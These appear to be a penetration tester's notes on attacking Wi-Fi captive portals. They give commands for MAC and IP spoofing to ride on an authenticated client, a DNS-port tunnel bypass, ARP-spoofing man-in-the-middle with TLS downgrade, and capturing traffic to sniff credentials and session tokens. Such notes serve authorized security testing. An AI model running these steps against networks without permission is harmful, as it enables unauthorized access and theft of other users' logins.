# Connection Process

* Connect to WiFi
* Get an IP from DHCP
* DNS Hijack the user to get to the Captive Portal page
* User will authenticate (Credentials, voucher, access code, payment etc.)
* The user is then granted access
    * This could be a FW rule change, MAC being added to allowlist etc.



# Wireless network recon

* Identify the gateway - this will likely correspond to the captive portal.

```
route -n
```

* Check to see if ICMP traffic is allowed

```
traceroute <ip>
traceroute -p 443 <ip>
traceroute -p 80 <ip>
```

* scan the captive portal with nmap/nuclei etc


# Captive Portal attacks

* MITM
* Credential Phishing
* Bypassing
* Attacks on the portal
    * SQLi
    * XSS

## MAC spoofing

* impersonate an authenticated client
* Put interface into monitor mode

```
airmon-ng start <interface>
```
* Scan the network for Wi-Fi AP and connected clients

```
airodump-ng --bssid <MAC> <interface>
```

* Identify the IP address of the MAC address

```
nmap -v -n -sn <ip range> | awk '/is up/ {print up}; {gsub (/\(|\)/,""); up = $NF}/MAC Address:/{print " => "$3;}'
```

* Switch the MAC address

```
ifconfig <interface> down
macchanger -m <mac> <interface>
ifconfig <interface> up
```

* Spoof the IP address

```
ifconfig <interface> <ip> netmask <mask>
route add default via <default gw>
```

https://raw.githubusercontent.com/crishoj/hack-captive-portals/refs/heads/master/hack-captive.sh

## Bypass via UDP 53

* If UDP 53 has been left open for connectivity tests
* Use dig to determine if DNS requests are allowed

```
dig google.com +short
```

* If the DNS request resolves to a private IP, the captive portal is intercepting traffic and handling DNS resolution.
* Check to see if UDP 53 is open on the network gateway

```
nmap -sU -sV -p 53 <ip>
```

* Configure OpenVPN client to establish a connection on UDP 53

## MiTM Attacks

* Conduct ARP spoofing attack, MITM and then:
    * Intercept traffic
    * DNS spoof
    * TLS downgrade

* Identify assigned IP and MAC of the Wireless adapter
* Scan the network to identify active clients
* Conduct arp spoofing attack

```
arpspoof -i <interface> -t <client IP> <Gateway IP>
arpspoof -i <interface> -t <Gateway IP> <client IP>
```

* Ettercap can also be used to do the attack
    * Select the interface then click the checkmark icon
    * Click scan for hosts
    * Click on the hosts list
    * Select SSL intercept from the MITM menu
    * Set the Gateway as target 1 
    * Initiate ARP poisoning attack from the MITM menu

### Sniffing credentials - HTTP portal

* Enable monitor mode

```
airmon-ng start <interface>
```

* scan

```
airodump-ng <interface>
```

* identify the target network and note the bssid MAC, then use airodump

```
airodump-ng --bssid <mac> <interface> -w credcap
airodump-ng --bssid <mac> <interface> -w sessioncap
```

* Load the capture in wireshark and use filters to find credentials, session tokens, 
